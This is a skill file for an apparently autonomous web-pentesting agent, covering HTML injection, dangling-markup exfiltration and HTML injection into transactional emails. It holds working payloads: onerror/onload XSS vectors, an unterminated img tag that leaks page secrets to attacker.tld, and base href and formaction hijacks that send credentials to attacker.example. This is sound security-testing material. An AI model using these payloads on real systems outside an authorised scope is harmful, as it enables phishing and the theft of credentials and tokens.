---
name: hunt-html-injection
description: >
  Use when testing reflected, stored, or email-rendered text inputs (search boxes, profile bios, comments, error messages, ticket titles) for unescaped HTML markup injection (<b>, <h1>, <a>, <form>), dangling-markup exfiltration, or transactional email HTML injection when <script>/JS events are blocked. Do not use when JS execution works (escalate to hunt-xss) or for DOM Clobbering/CSS-selector exfil (use hunt-dom).
---

# HTML Injection Testing

## Objective

Identify and verify unescaped HTML markup injection in web responses and transactional emails—including dangling-markup exfiltration—when JavaScript execution is restricted.

## When To Use

- Inputs reflected/stored in HTML responses or transactional emails (`H1 #1935628`, `#3556892`) where `<script>` is blocked.
- **Do NOT use when** JS execution is achievable (escalate to `hunt-xss`) or when chaining into DOM Clobbering/CSS selectors (use `hunt-dom`).

## Workflow Steps

## What is HTML Injection

HTML Injection occurs when user input is inserted into a page's HTML without escaping, so injected tags are rendered by the browser as markup rather than displayed as literal text. Unlike XSS, the injected content does not require JavaScript execution — injecting `<b>`, `<h1>`, `<a>`, `<img>`, or `<form>` tags is sufficient.

**To PROVE impact unambiguously, escalate to an active vector carrying a unique numeric canary** — e.g. `"><img src=x onerror=alert(91234)>` or `<svg onload=alert(91234)>`. A distinctive 4+ digit number (not `alert(1)`) distinguishes YOUR reflected injection from the example payloads practice pages embed in their own hint text. Proof = the raw, unescaped vector with your canary appears in the response.

**Impact:**
- Phishing via injected `<form>` or `<a href="attacker.com">` tags
- UI defacement — `<h1>HACKED</h1>` renders visually on the page
- Credential harvesting via injected login forms
- Redirect via `<meta http-equiv="refresh">`
- Stepping stone to XSS (may be blocked by WAF on `<script>` but not `<img onerror>`)
- **Dangling-markup exfiltration** — even with `<script>` and event handlers filtered, an *unterminated* tag can capture page content that follows it. Inject `<img src='//attacker.tld/log?html=` (no closing quote/`>`); the browser treats everything up to the next `'` as the URL, leaking any CSRF token, secret, or PII rendered after your injection point to your server. Works where full XSS is blocked but raw `<` is reflected.
- **Email/notification-context injection** — a field reflected unescaped into a transactional email (signup confirmation, admin alert, support-chat transcript) renders injected `<a>`/`<img>`/dangling markup in the *recipient's* inbox — an audience the web UI can't reach, and often the only place HTML is rendered unfiltered. Inject into name/subject/comment, then read the raw email source. Disclosed class: <https://hackerone.com/reports/1935628>, <https://hackerone.com/reports/3556892>.

## Attack Surface

Any input that is reflected or stored and then displayed in an HTML context:
- Search boxes (`?q=`)
- Comments, feedback, reviews
- Profile fields (name, bio, username)
- Error messages (`?error=`, `?message=`)
- Subject / body of contact forms
- Admin-visible fields (ticket titles, usernames in logs)

## Autonomous Testing Priority

**Inject a recognisable HTML tag with a unique canary string. Unescaped angle brackets in the response = confirmed injection.**

**Pattern 1 — Basic HTML tag injection:**
```
<b>CANARY</b>
"><b>CANARY</b>
```
Use a unique string as CANARY (something distinct to this test run). **Proof:** the response contains `<b>CANARY` with literal `<` angle brackets — not `&lt;b&gt;CANARY`. A properly encoded app would escape `<` to `&lt;`.

**Try multiple tag types when `<b>` is filtered:**
- `<h1>CANARY</h1>` — heading tag (often less filtered)
- `<img src=x onerror=CANARY>` — attribute context
- `<a href="https://attacker.com">click</a>` — link injection (phishing proof)

**For stored injection:** inject into the storage endpoint, then GET the page where the value is displayed and check for unescaped tags.

**Escalate immediately:** if `<b>` injection works, try `<script>alert(1)</script>` — the same unsanitised input may allow full XSS.

## Proof

Confirmed when your injected tag appears in the response body with literal `<` angle brackets (not HTML-encoded). A safe app renders `&lt;b&gt;CANARY&lt;/b&gt;`; a vulnerable app renders `<b>CANARY</b>`.

## Distinguishing HTML Injection from XSS

- HTML injection: `<b>text</b>` renders as **text** in the browser — no JS execution needed.
- XSS: `<script>alert(1)</script>` executes JavaScript.

Some WAFs block `<script>` but pass `<b>` or `<img>` — start with non-script tags, then escalate.

<!-- VULNIX-ADDED: <base href> relative-link hijack & HTML-injection-to-formaction credential phishing check -->
### `<base href>` Relative-Link Hijack & `<button formaction>` Phishing Escalation
- **`<base href="https://attacker.example/">` injection**: When HTML tags are allowed in a page that loads relative scripts or forms (`<script src="/js/app.js">`, `<form action="/login">`), injecting `<base href="https://attacker.example/">` above them hijacks relative resource resolution (note: check CSP `base-uri` first).
- **`<button formaction="https://attacker.example">` hijack**: Even without `<form>`, injecting `<button form="loginForm" formaction="https://attacker.example">` inside an existing form redirects victim credentials on submit.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **Raw Unescaped Markup & Context Proof**: Confirm literal `<tag>CANARY` (not `&lt;tag&gt;`) appears in the live HTTP response or received email MIME source and renders as active markup.
- **Impact Separation**: Distinguish HTML-only injection (Low/Medium) from XSS, and prove dangling-markup via actual Collaborator hits carrying trailing page data.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Test email-context HTML injection exclusively against your own test inboxes—never send crafted HTML to third parties.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Locates reflected/stored parameters rendered in HTML pages, email notifications, and PDF/export templates.
- **test-agent:** Tests HTML tag injection, form/phishing overlay injection, CSS/dangling-markup exfiltration, and escalation to XSS or server-side PDF SSRF.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: Stored HTML Injection in Transactional Invitation Email (CWE-79 / CWE-80)
- **Endpoint/Target**: `POST /api/v1/org/invite` (`inviterName`)
- **Evidence**: Submitting `Alice <a href="https://attacker.example/verify">Verify</a>` rendered unescaped `<a>` markup inside the `text/html` MIME body of the invitation email received in our test inbox (while `<script>` was stripped).
- **Severity**: Medium (CVSS 5.4) — Brand-trusted phishing link injection in official emails.
- **Reproduction Steps**:
  1. Set `inviterName` to include `<a href="https://attacker.example/verify">Verify</a>` and invite `qa-bob@example.com`.
  2. Inspect raw MIME HTML part and confirm literal unescaped `<a>` tag.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
